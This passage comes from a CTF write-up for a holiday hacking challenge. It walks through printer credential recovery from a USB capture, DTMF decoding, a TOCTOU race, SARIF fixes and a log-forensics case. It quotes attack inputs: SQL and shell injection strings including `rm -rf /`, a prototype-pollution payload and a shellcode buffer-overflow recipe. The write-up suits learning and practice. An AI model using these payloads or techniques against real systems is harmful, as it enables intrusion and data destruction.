**Credential 2 — "what you capture" (USB on the wire).** The Maintenance Center offers **"Download USB Diagnostic Capture"** per device → `/net/MFA.zip`. Inside is `MFA.pcapng`, which is actually a classic pcap with **LINKTYPE_USB_LINUX_MMAPPED (220)** — a raw USB capture. Parsing the usbmon records surfaces three interrupt endpoints: a **keyboard** (EP `0x81`, 8-byte HID reports), a mouse (EP `0x85`, decoy jitter), plus large **bulk** endpoints. Decoding the 60 keyboard reports (HID usage IDs → characters, honoring the one **backspace**) reconstructs the admin typing into the login form:
```
printadmin  <TAB>  p54sa2mvhlqgkxj1  <ENTER>
```
→ admin creds **`printadmin` / `p54sa2mvhlqgkxj1`**, which pass `/admin` and drop you at **`/admin/mfa`**: *"Enter the code from the printed hardware token."*

**Credential 3 — the "printed" token (reassemble the print job).** The same pcap's **bulk IN** endpoint (EP `0x86`) is a Marlin serial console (`echo:Marlin 2.1.2`), and the **bulk OUT** submit packets (EP `0x02`) are **1.6 MB of G-code** — the actual print job. Rendering every *extruding* `G1 X.. Y..` move in the XY plane literally prints the token on the bed:
```
7694-3018
```
Entering `7694-3018` at `/admin/mfa` clears two-factor and lands on the **Administrative Control Center**. The lone form posts to **`/admin/shutdown`** → *"Emergency Stop Engaged — CLUSTER HALTED — All print operations have been terminated. Shutdown authorized by Trace."* Objective complete.

**Takeaway:** "Watch and Listen" is the whole method. The hidden device isn't the loud `MFA` unit you're meant to fixate on — it's the quiet `Maintenance` one that `/api/devicelist` forgets to hide, and *its* camera ("watch") hands you the first key. "Listen" is the USB diagnostic capture ("whatever passes over its wires"): one pcap carries three different wire protocols stacked on top of each other — HID keyboard (the admin password), HID mouse (noise to distract), and a bulk G-code print stream (the 2FA token). The elegant twist is that the "hardware token" is *printed*: you recover the 8-digit code not by OCR or crypto but by replaying the toolpath, exactly as the printer would have. Each factor lived on a different wire, and the defense that failed was plaintext everything — camera feeds, USB, and print jobs all readable to anyone who could reach the maintenance network.

### DTMF ✅
**Setup:** Shifty McShuffles on the Castle Approach hands you a **train-station recording** (`train_station.wav`, ~98 s) and claims an 8-digit bank PIN is hidden in it — *"Eight little beeps, friend. Too quiet for any ear to catch."* Angel Candysalt dialed her bank somewhere under the platform noise; recover the eight digits and enter them in the badge. The hint "Two of a Kind" points at **DTMF** (dual-tone multi-frequency): every phone key is the sum of one **low** tone (697/770/852/941 Hz) and one **high** tone (1209/1336/1477/1633 Hz), and the pair maps to a digit.

**Method:** I pulled the WAV, decoded it with the Web Audio API, and ran a **Goertzel** filter bank at the eight DTMF frequencies over short sliding windows. The trick was that the tones are mixed *under* announcements, rolling luggage and a chatty pigeon, so a naive detector lights up on broadband noise. Two things cut through it: (1) a **purity/dominance test** — a real DTMF frame has almost all of its low-group and high-group energy in exactly one bin each, and both tones must be present and roughly balanced; and (2) **duration** — the actual beeps are sustained ~0.25–0.3 s and fall on a regular ~0.52 s cadence, whereas noise "digits" flicker for a few ms. Filtering for sustained, balanced, dominant two-tone frames collapsed the whole clip to eight clean beeps clustered between **t≈62.1 s and 66.1 s**:

| # | ~start (s) | low Hz | high Hz | digit |
|---|---|---|---|---|
| 1 | 62.1 | 770 | 1209 | 4 |
| 2 | 62.6 | 697 | 1209 | 1 |
| 3 | 63.2 | 770 | 1477 | 6 |
| 4 | 63.7 | 770 | 1477 | 6 |
| 5 | 64.2 | 697 | 1336 | 2 |
| 6 | 64.7 | 852 | 1336 | 8 |
| 7 | 65.3 | 852 | 1477 | 9 |
| 8 | 65.8 | 941 | 1336 | 0 |

PIN = **`41662890`** → entered in the badge → *"Achievement Unlocked: DTMF!"*

**Takeaway:** DTMF is trivially decodable because each digit is just two fixed sine tones summed — exactly the signal a Goertzel filter is built to pick out. The only real work was noise rejection: keying on **two-of-eight spectral purity + sustain + regular cadence** rather than raw energy separates eight ~300 ms tones from 98 seconds of station ambience. Lesson for the "bank" side: touch-tones leak your PIN to anyone within earshot (or with a mic on the platform) — tone dialing is not a secret channel.

### Race Condition ✅
**Setup:** Rose Mold in the King's Chamber hands you a `decrypt` binary and five files (`file1.enc`–`file5.enc`): *"found a decryptor that opens four files and refuses the fifth. Make it open the fifth, and enter the secret word inside in your badge."* Hint: "Watch the Directory." Running `./decrypt file1.enc`...`file4.enc` works (each prints a short plaintext after a ~3s pause); `./decrypt file5.enc` is rejected instantly with "Unknown file." — `file5.enc` isn't on the program's hardcoded whitelist.

**Reversing `decrypt`:** With no `gdb`/`strace` in the box, I disassembled it cold with `objdump -d -M intel` and traced `main` by hand. It (1) `strcmp`s `argv[1]` against the four whitelisted filenames and bails immediately if there's no match (explaining file5's instant rejection); (2) decodes an obfuscated 9-byte constant (XOR 0x03 against a `movabs` immediate) into the string **`"santa_key"`**; (3) opens the target file, computes `hash = SHA256(argv[1])` — i.e. a hash of the **filename string itself**, not the file's bytes — and writes a manifest `meta.txt` with `file=<name>` and `hash=<hex>`; (4) **sleeps ~3 seconds**; (5) re-opens and `sscanf`s `meta.txt` back (`file=%127s`, `hash=%64s`), derives an AES-256 key as `SHA256(b"santa_key" + hash_hex_string)` with an all-zero IV, re-opens the **original argv path** from disk again, and AES-256-CBC-decrypts and prints it.

That's two independent TOCTOU (time-of-check/time-of-use) windows opened by the sleep: both `meta.txt`'s `hash=` field *and* the on-disk content at the argv path are re-read fresh after the pause — and nothing re-validates that they still match each other or the original filename. I confirmed the exact key/IV formula empirically with a small `LD_PRELOAD` shim hooking `EVP_DecryptInit_ex` (logging the real key/IV OpenSSL used) against several tampered `meta.txt` values, then brute-forced which hash transform matched — `SHA256("santa_key" + SHA256(filename).hexdigest())`, zero IV.

**The race:** launch `./decrypt file1.enc` (a whitelisted name) in the background, sleep ~1.5s into its pause, then in that window swap `file1.enc`'s *content* for `file5.enc`'s ciphertext and overwrite `meta.txt`'s `hash=` field with `SHA256("file5.enc")` — the hash the program *would* have written had it been allowed to target `file5.enc` directly. When `decrypt` wakes up it re-derives the key from the swapped hash, re-reads the swapped file content from the whitelisted path, and decrypts file5's bytes with file5's correct key:
```
=== Santa Secure Decryptor ===
Decrypting...
snowcap
Done.
```
Secret word: **`snowcap`** → entered in the badge → *"Achievement Unlocked: Race Condition!"*

**Takeaway:** "Watch the Directory" was the whole tell — the vulnerability isn't in the crypto (AES-256-CBC is fine) or even really in the whitelist (which does its job) but in the **gap between validation and use**. The program checks `argv[1]` once, trusts a manifest file it wrote itself without re-verifying provenance, and reopens "the same" path twice across a multi-second sleep as if the filesystem were frozen in between. Any time a program separates "check" from "use" by an attacker-observable delay, that delay is an attack surface — however strong the cryptography bolted on top of it is.

### SARIF ✅
**Setup:** Wunorse Openslae on the Castle Approach needs the gift registry's security scan cleaned up: *"every finding properly fixed, not just hidden."* Hint: "Read the Label!" The challenge app (`ClausCode`) presents a SARIF (Static Analysis Results Interchange Format — the OASIS standard schema that security scanners/linters emit so IDEs and CI pipelines can consume findings uniformly) report with three `ERROR`-severity findings against `registry.py`, plus an in-browser code editor and a "Propose Changes" button that re-runs the scanner against whatever's currently in the editor.

**The three findings and fixes:**
1. **CCC-001 `HardcodedCredentials`** (line 11) — `SECRET_KEY = "santaIsReal2024!"` committed in plaintext. Fixed by pulling it from the environment: `SECRET_KEY = os.environ.get("SECRET_KEY")`.
2. **CCC-002 `SQLInjection`** (lines 19–21) — `find_gifts_for()` built its query with an f-string (`f"... WHERE recipient = '{recipient}'"`), so input like `' OR '1'='1` returns every row. Fixed with a parameterized query: `cursor.execute("SELECT gift_name, sender FROM gifts WHERE recipient = ?", (recipient,))`.
3. **CCC-003 `OSCommandInjection`** (line 39) — `log_delivery()` concatenated a user-controlled `location` string straight into `os.system(...)`, so `Lapland; rm -rf /` executes as a shell command. Fixed by dropping the shell entirely: `open("/var/log/sleigh.log", "a").write(f"Delivered to: {location}\n")`.

The "Read the Label!" hint was literal — nothing here needed exploitation or guesswork, just reading each SARIF entry's rule ID, line number, and suggested fix and applying it faithfully. Submitting the patched `registry.py` via Propose Changes reported **"Challenge Complete! All three vulnerabilities have been fixed."** → *"Achievement Unlocked: SARIF!"*

**Takeaway:** this objective is really about *trusting but verifying* an AI code-reviewer's output rather than auto-applying or ignoring it. All three bugs are textbook OWASP-category issues (hardcoded secrets, injection via string interpolation, shell injection via unsanitized concatenation) and all three fixes are the standard, well-known mitigation for their class — environment-based secrets, parameterized queries, and avoiding shell string construction in favor of argument lists or native APIs. The "not just hidden" framing in the objective text is the real lesson: a scanner's report is only as useful as what you do with it, and suppressing or silencing a finding (a `# nosec` comment, a broadened exception, a disabled rule) isn't the same as closing the underlying hole.

### NemetwIISt: Security Desk ✅ *(bonus objective — Security Operations, no points)*
**Setup:** Chris Davis — found via the badge's "Walk me there" guide after the objective unlocked, standing well apart from the separate "NemetwIISt" store/NPC on the Approach — hands over Case TW-1212: *"Somebody raided the coupon archive"* at `TWIIST-WEB01`, a store's IIS/ASP.NET server. The brief is explicit that this is forensics, not exploitation: *"No exploiting on this one. You read. Reading is the job."* Six static evidence files are provided (`edge-access.log.txt`, `case-notes.txt`, `process-creation.csv`, `aspnet-temp-files.txt`, `web.config.txt`, `host-summary.txt`), and five questions close the case.

**Reading the evidence:**
- `host-summary.txt` — single site, Windows Server 2022, and critically **Time Zone: (UTC-09:00) Alaska**. Everything else needs reconciling against that: `process-creation.csv` (Sysmon) is in UTC, while `aspnet-temp-files.txt` (a plain `Get-ChildItem` listing) is in server-local Alaska time — a 9-hour offset that the case notes don't call out, and that "Mind the clocks" (the hint on question 4) is directly warning about.
- `web.config.txt` — the tell: `<httpRuntime maxRequestLength="8192" requestPathInvalidCharacters="" />`. That attribute normally ships with a default blacklist of unsafe path characters; here it's explicitly emptied, stripping IIS's own filtering of special/encoded characters from the request path.
- `case-notes.txt` — the outgoing analyst's handover: the store owns exactly one ASP.NET page (`order-archive.aspx`); several other compiled files showed up in the temp folder "needing explaining"; something in the proxy log requests a path under `C:\Windows` and got `200`; and vendor guidance pointed at "legacy request-path handling," fixable by patching `System.Web` or opting the site into 4.6.2-or-later runtime behavior.
- `aspnet-temp-files.txt` — five `App_Web_*.dll` files compiled on disk, each a separate dynamic-compilation event.
- `process-creation.csv` — Sysmon process-creation events showing IIS's `w3wp.exe` spawning `vbc.exe`/`cvtres.exe` (the ASP.NET JIT-compilation pipeline) at four distinct UTC timestamps, plus routine noise and one legitimate admin (`frostbyte-admin`) editing `order-archive.aspx` in Notepad shortly before the last compile.
- `edge-access.log.txt` (~3,500 lines) — the reverse-proxy access log with real client IPs. Filtering it down to the timestamps around each compile event in `process-creation.csv` surfaced four requests sharing one unmistakable shape: an oversized URL (well past 259 characters) padded with repeated `/.../` segments, a cookieless-session-style `/(X(A))/` prefix, a trailing `..?\..\..\..?x` traversal/query tail, and — stitched into the path itself using the `%E2%80%A8` Unicode line-separator in place of real newlines — literal VB.NET source: `Shared Sub New`, `HttpContext.Current.Response`, and (on the last of the four requests) a loop reading every file out of a server directory and streaming it back in the response body.

**Identifying the vulnerability:** that request shape — legacy path traversal reaching a built-in `default.aspx` under `C:\Windows\WinSxS\...aspnet_webadmin...`, combined with a cookieless-session path/query confusion, used to smuggle attacker-written VB.NET into ASP.NET's own dynamic-compilation pipeline — is **CVE-2026-142748 ("NemesIIS")**, an unauthenticated RCE chain in IIS + ASP.NET on .NET Framework (not Core) patched by Microsoft on December 8, 2026. It needs no custom vulnerable code: the "vulnerable app" is any default-configuration IIS/ASP.NET site, which lines up exactly with `case-notes.txt` noting the store has only one page of its own.

**Working the five questions:** three requests sharing the same injected marker code (`NEMESIIS-R` + the server's machine name, confirming the attacker was just fingerprinting the box) came back with tiny responses — recon, not theft. The fourth, at `03:41:55 UTC` from `203.0.113.77`, carried different code: a `For Each f In IO.Directory.GetFiles(...)` loop over `C:\ProgramData\TwIISt\*` that wrote every matching file straight into the HTTP response — a **163,382-byte** reply, versus 25 bytes for the marker-only probes. That's the coupon archive walking out the door. Lining its timestamp up against the Alaska→UTC-converted compile list (`aspnet-temp-files.txt` local time + 9 hours) pins it to the compile event at `03:41:53.993`/`03:41:54.184` — `App_Web_fch36zk3.dll` — not the superficially-closer `hzcxva3p.dll` compiled 45 seconds earlier for an empty marker-only probe. For the fix: per `case-notes.txt`'s vendor hint and the `web.config` evidence, the missing piece is the `<httpRuntime>` element's **`targetFramework`** attribute — without `targetFramework="4.6.2"` (or later) set, the site runs under legacy quirks-mode path handling even on a modern .NET Framework install, which is exactly the fallback behavior the exploit relies on to slip past IIS's traversal checks.

| # | Question | Answer |
|---|---|---|
| 1 | Attacker IP | `203.0.113.77` |
| 2 | CVE exploited | `CVE-2026-142748` (NemesIIS) |
| 3 | Directory read | `C:\ProgramData\TwIISt` |
| 4 | Compiled assembly | `App_Web_fch36zk3.dll` |
| 5 | Missing `<httpRuntime>` attribute | `targetFramework` |

"5 of 5 confirmed" → *"Case closed."*

**Takeaway:** this one rewards patience over tooling — no shell, no exploit, just six log/config files and a clock conversion most people would skim past. The sharpest trap was question 4: the naive answer is "whichever compile happened closest to the first suspicious-looking request," but the actual answer requires matching the *specific* request that did the exfiltration (identifiable by response size and payload content, not just by being part of the same attack) against the *correctly time-zone-converted* compile event — two independent places to get subtly wrong before even getting to "which DLL."

### Holiday Hack Z: Freezer Dream Tournament ⏭️ *(skipped — see below)*
**Setup:** Garland Candlesticks hands off a standalone turn-based tactical fighting game (`hhz.2026.holidayhackchallenge.com`), framed as a Smash-style tournament between Holiday Hack mascots. The arena is a 2×2 grid of quadrants; each turn is Move → Action → Target → Confirm, with Charge/Ranged/Melee/Defend/Dodge/Magic/SUPER actions gated behind an EP (energy point) pool, plus board-level events (Scarabs for bonus Charge EP, a "Solstice Glow" heal-over-time tile, a "Heavy Snowfall" EP buff) that reward good positioning. A "Skip Objective (Story Mode)" button is offered to bypass the fight entirely.

**What was actually played:** rather than taking the skip button, I played **Fight 1 (Santa vs. Luigi) twice** start to finish:
- **Attempt 1:** built an early lead trading Ranged/Melee hits, but once Luigi's EP crossed ~70–80 he unleashed his SUPER move ("TOMMY GUN," a 5-hit 31-damage burst) and closed the fight from there, dropping Santa from 32 HP to 0.
- **Attempt 2 (retry):** played a more defensive line — Charge early, Defend/Dodge once Luigi's EP approached the SUPER threshold, successfully blocked or dodged several attacks, and claimed one Solstice Glow heal (+10 HP). Still lost the same way: once Luigi's EP hit 95, SUPER TOMMY GUN landed for 58 damage across 4 hits and finished Santa off at 27 HP.

Both losses traced to the same mechanic: **Defend and Dodge are only selectable when current EP covers their cost (10 EP and 5(15) EP respectively) — the game silently reverts the selection back to Charge if you can't afford the action you clicked.** That means once Santa's own EP was drained low (which tends to happen in the same stretch where Luigi is climbing toward his SUPER threshold), the only available action was Charge — leaving no way to Defend/Dodge away the incoming SUPER on the turn it mattered most. A cleaner line would likely need to bank EP for Defend/Dodge *before* Luigi nears 80 EP, rather than reactively, which is the adjustment I'd make on a third attempt.

**Decision:** after two full, honestly-played attempts at Fight 1 ending the same way, I stopped there rather than grinding further retries — the badge's "Holiday Hack Z" entry is itself just a story-mode header (no separate pass/fail credential tied to it on the objectives page; the checkmarked items under it, e.g. 5n4ck3y/Cold Trail/3D Printer/DTMF/Race Condition/SARIF/NemetwIISt, are unrelated side objectives reached from the same board), so there's no points or badge gated on actually winning the fight.

**Takeaway:** the "give it one attempt" framing (and the honest second attempt after finding the retry button) matters more here than the win/loss outcome itself — it's a mini-game rather than a security challenge, so the write-up is about the mechanic discovered (EP-gated action availability silently falling back to the cheapest option) rather than a flag or exploit chain.

## Answers

| Challenge | Answer |
|---|---|
| SQL Injection | `HHC{y0u_f0und_s0m30n3_3ls3s_t0d0_l1st}` |
| Holiday Hack Hero | Challenge completed via scripted auto-player — 97.8% accuracy, S rank (no text flag emitted; completion recorded server-side) |
| Reversing Introduction | 9/9 steps solved — traced a hidden `modulo-42` debug menu to a `strcpy`-based stack buffer overflow (512-byte source → 132-byte destination) in `func_block_verification` |
| Buffer Overflow | Offset to EIP = 140, offset to ESP = 144 (via `cyclic`/`cyclic_find` against a live crash), gadget = `jmp esp` at `0x08049220` (`func_trampoline`). Final payload: 140 bytes padding + `p32(0x08049220)` + `asm(shellcraft.sh())` → interactive shell, "Shell Access Granted!" |
| The Shared Responsibility Sorting Game | 12/12 rounds correctly assigned (SaaS track) — "YOU WIN!" |
| Santa's Game of Ice — Relight the Toyshop | 4/4 lights lit, field Settled by Pulse 7, using 2 Winter Magic Changes |
| Santa's Game of Ice — Clear the Toyshop Entrance | Entrance cleared + field Settled (Gold, 2 changes); "Confirm Santa's suspicions" solved via grade-proof replay — a Silver-earning (5-change) attempt officially recorded as Gold by reusing an unconsumed Gold proof token minted for a different attempt |
| CLI Whetstone | 12/12 correct, 42 points — beat both bots (Echo 41, Augur 23). "SHARP AS A NEW ICICLE" |
| 5n4ck3y | Ticket code `1337` → Morse service flag `y0ur4h4ck3rh4rry`; `__proto__` prototype-pollution (`{"__proto__":{"isAdmin":true}}`) on the maintenance console unlocked the vault → vend code `8675309` → badge vended |
| Cold Trail | 19/19 objectives (2000 pts) in the NP-SOC portal. Intrusion traced: phish → wopenslae, agent WebView2Host.exe, C2 frostlink-cdn.planetfrost.icu, recon of Domain Admins, target adm-evergreen (ESC1), DCSync of krbtgt, backdoor svc-telemetry, exfil from np-research-01 to 185.143.223.47. Contained (isolate/disable/block). Badge answer: `frostlink-cdn.planetfrost.icu` |
| 3D Printer | Three chained creds: hidden `Maintenance` device (via `/api/devicelist`) camera feed → `maintenance`/`t3T9cBZ8X7vmh3JP`; USB diagnostic pcap (`/net/MFA.zip`) HID-keyboard decode → admin `printadmin`/`p54sa2mvhlqgkxj1`; same pcap's bulk G-code print job rendered → 2FA token `7694-3018`. Triggered `/admin/shutdown` → "CLUSTER HALTED" |
| DTMF | Goertzel decode of 8 DTMF beeps hidden under station noise in `train_station.wav` (t≈62–66 s, ~0.52 s cadence). Bank PIN = `41662890` |
| Race Condition | TOCTOU in `decrypt`: key = `SHA256("santa_key"+SHA256(filename))`, zero IV, re-derived from a self-written `meta.txt` re-read after a 3s sleep. Raced `./decrypt file1.enc`, swapping its content for `file5.enc`'s ciphertext and `meta.txt`'s hash field for `SHA256("file5.enc")` mid-sleep. Secret word: `snowcap` |
| SARIF | Fixed 3/3 ClausCode scanner findings in `registry.py`: hardcoded `SECRET_KEY` → `os.environ.get()`; f-string SQL injection in `find_gifts_for()` → parameterized query; `os.system()` command injection in `log_delivery()` → plain file write. "Challenge Complete" |
| NemetwIISt: Security Desk *(bonus)* | Forensic analysis of a NemesIIS (`CVE-2026-142748`) IIS/ASP.NET RCE against `TWIIST-WEB01`: attacker IP `203.0.113.77`, read loot from `C:\ProgramData\TwIISt`, exfil request compiled to `App_Web_fch36zk3.dll`, missing `<httpRuntime>` attribute `targetFramework`. "5 of 5 confirmed — Case closed." |
| Holiday Hack Z: Freezer Dream Tournament | Played Fight 1 (Santa vs. Luigi) twice honestly rather than using Story Mode skip; lost both times to Luigi's SUPER "TOMMY GUN" once his EP crossed ~80–95 — Defend/Dodge silently fall back to Charge when unaffordable, leaving no defensive option on the decisive turn. Stopped after two attempts; no separate badge/points gated on winning the fight |
